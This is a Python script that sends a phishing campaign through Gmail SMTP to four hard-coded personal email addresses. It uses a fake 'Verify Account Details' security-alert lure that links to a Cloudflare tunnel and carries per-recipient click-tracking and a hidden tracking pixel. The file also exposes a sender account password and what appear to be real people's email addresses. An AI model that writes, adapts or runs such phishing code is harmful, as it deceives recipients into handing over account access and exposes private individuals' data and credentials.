import smtplib
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
import time

# --- Configurations ---
TARGET_EMAILS = [
    "dhomasaathwika@gmail.com",
    "spurthigoud341@gmail.com",
    "manugoud855@gmail.com",
    "shanusharanya55@gmail.com"
]
SENDER_EMAIL = "securityalert8@gmail.com"
SENDER_PASSWORD = "ivlgtvinezmtxqcw" 

# Active Cloudflare Link
PUBLIC_URL = "https://electoral-remedy-came-misc.trycloudflare.com"

def send_phishing_emails(email_list, subject, body_html):
    try:
        server = smtplib.SMTP('smtp.gmail.com', 587)
        server.starttls()
        server.login(SENDER_EMAIL, SENDER_PASSWORD)

        for to_address in email_list:
            msg = MIMEMultipart()
            msg['From'] = SENDER_EMAIL
            msg['To'] = to_address
            msg['Subject'] = subject
            
            formatted_body = body_html.replace("{EMAIL_TOKEN}", to_address)
            msg.attach(MIMEText(formatted_body, 'html'))
            
            server.sendmail(SENDER_EMAIL, to_address, msg.as_string())
            print(f"Tracking email dispatched to {to_address}")
            time.sleep(1)
        server.quit()
    except Exception as e:
        print(f"SMTP Error: {e}")

if __name__ == '__main__':
    phishing_email_subject = "Action Required: Update Your Account Information"
    
    phishing_email_body = f"""
    <html>
    <body>
        <p>Dear User,</p>
        <p>We noticed some unusual activity in your account.</p>
        <p>Please update your account parameters by clicking the validation button below:</p>
        <br>
        <a href="{PUBLIC_URL}/click?email={{EMAIL_TOKEN}}" 
           style="background:#dc3545; color:white; padding:12px 20px; text-decoration:none; font-weight:bold; border-radius:5px;">
           Verify Account Details
        </a>
        <br><br>
        <img src="{PUBLIC_URL}/track_open?email={{EMAIL_TOKEN}}" width="1" height="1">
    </body>
    </html>
    """
    
    print("Dispatching campaign emails targeting public endpoint...")
    send_phishing_emails(TARGET_EMAILS, phishing_email_subject, phishing_email_body)
    print("All emails sent out successfully. Monitor your separate Flask and Cloudflare windows for traffic.")